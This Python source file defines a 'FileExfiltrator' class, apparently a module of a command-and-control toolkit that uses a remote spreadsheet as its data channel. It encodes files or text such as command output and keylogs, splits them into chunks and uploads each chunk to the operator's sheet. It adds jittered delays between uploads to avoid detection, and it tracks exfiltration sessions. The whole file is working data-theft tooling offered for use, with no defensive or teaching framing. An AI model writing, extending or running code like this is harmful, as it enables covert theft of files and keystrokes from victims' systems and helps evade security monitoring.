"""
File exfiltration module with chunking and jitter
Refactored from mission.py (Johannes)
"""
import os
from pathlib import Path
import sys
# Setup project imports
from common import import_helper

from common.config import AGENT_CREDENTIALS, DATA_TYPES
from common.utils import (
    encode_file,
    chunk_data,
    calculate_chunks,
    generate_session_id,
    get_timestamp,
    jitter_sleep,
    get_file_hash
)
from common.sheet_manager import AgentSheetManager


class FileExfiltrator:
    """Handles file exfiltration with chunking and jitter"""

    def __init__(self, agent_sheet_id: str):
        self.agent_sheet_id = agent_sheet_id
        self.sheet_manager = AgentSheetManager(AGENT_CREDENTIALS, agent_sheet_id)

    def exfiltrate_file(self, file_path: str, data_type: str = None) -> str:
        """
        Exfiltrate a file to the agent's sheet
        Returns: session_id for tracking
        """
        if not os.path.exists(file_path):
            raise FileNotFoundError(f"File not found: {file_path}")

        if data_type is None:
            data_type = DATA_TYPES['FILE_CHUNK']

        print(f"[*] Starting exfiltration: {file_path}")

        # Generate session ID
        session_id = generate_session_id(file_path)
        file_hash = get_file_hash(file_path)

        print(f"[*] Session ID: {session_id}")
        print(f"[*] File hash: {file_hash}")

        # Encode file
        encoded_data = encode_file(file_path)
        file_size = len(encoded_data)

        # Chunk data
        chunks = chunk_data(encoded_data)
        total_chunks = len(chunks)

        print(f"[*] File size: {file_size} bytes (encoded)")
        print(f"[*] Total chunks: {total_chunks}")
        print(f"[*] Beginning upload with jitter...")

        # Upload chunks with jitter
        for i, chunk in enumerate(chunks):
            timestamp = get_timestamp()

            try:
                self.sheet_manager.write_exfil_chunk(
                    timestamp=timestamp,
                    session_id=session_id,
                    chunk_index=i,
                    total_chunks=total_chunks,
                    payload=chunk,
                    data_type=data_type
                )

                print(f"[+] Chunk {i + 1}/{total_chunks} sent ({len(chunk)} bytes)")

            except Exception as e:
                print(f"[!] Error sending chunk {i}: {e}")
                print(f"[*] Attempting to continue...")

            # Jitter delay (except for last chunk)
            if i < total_chunks - 1:
                jitter_sleep()

        print(f"[+] Exfiltration complete: {file_path}")
        print(f"[+] Session ID: {session_id}")
        return session_id

    def exfiltrate_text(self, text: str, session_id: str = None, data_type: str = None) -> str:
        """
        Exfiltrate raw text data
        Useful for command output, keylogs, etc.
        """
        import base64

        if data_type is None:
            data_type = DATA_TYPES['COMMAND_OUTPUT']

        if session_id is None:
            session_id = generate_session_id(f"text_{get_timestamp()}")

        print(f"[*] Exfiltrating text data (session: {session_id})")

        # Encode text to base64 (for safe transmission)
        text_bytes = text.encode('utf-8')
        encoded_text = base64.b64encode(text_bytes).decode('utf-8')

        # Chunk encoded text
        chunks = chunk_data(encoded_text)
        total_chunks = len(chunks)

        for i, chunk in enumerate(chunks):
            timestamp = get_timestamp()

            self.sheet_manager.write_exfil_chunk(
                timestamp=timestamp,
                session_id=session_id,
                chunk_index=i,
                total_chunks=total_chunks,
                payload=chunk,
                data_type=data_type
            )

            print(f"[+] Chunk {i + 1}/{total_chunks} sent")

            if i < total_chunks - 1:
                jitter_sleep()

        print(f"[+] Text exfiltration complete")
        return session_id

    def list_sessions(self) -> list:
        """Get list of all exfiltration sessions"""
        exfil_data = self.sheet_manager.get_exfil_data()
        sessions = {}

        for record in exfil_data:
            session_id = record.get('Session_ID')
            if session_id not in sessions:
                sessions[session_id] = {
                    'session_id': session_id,
                    'type': record.get('Type'),
                    'chunks_sent': 1,
                    'total_chunks': record.get('Total_Chunks'),
                    'first_chunk_time': record.get('Timestamp')
                }
            else:
                sessions[session_id]['chunks_sent'] += 1

        return list(sessions.values())
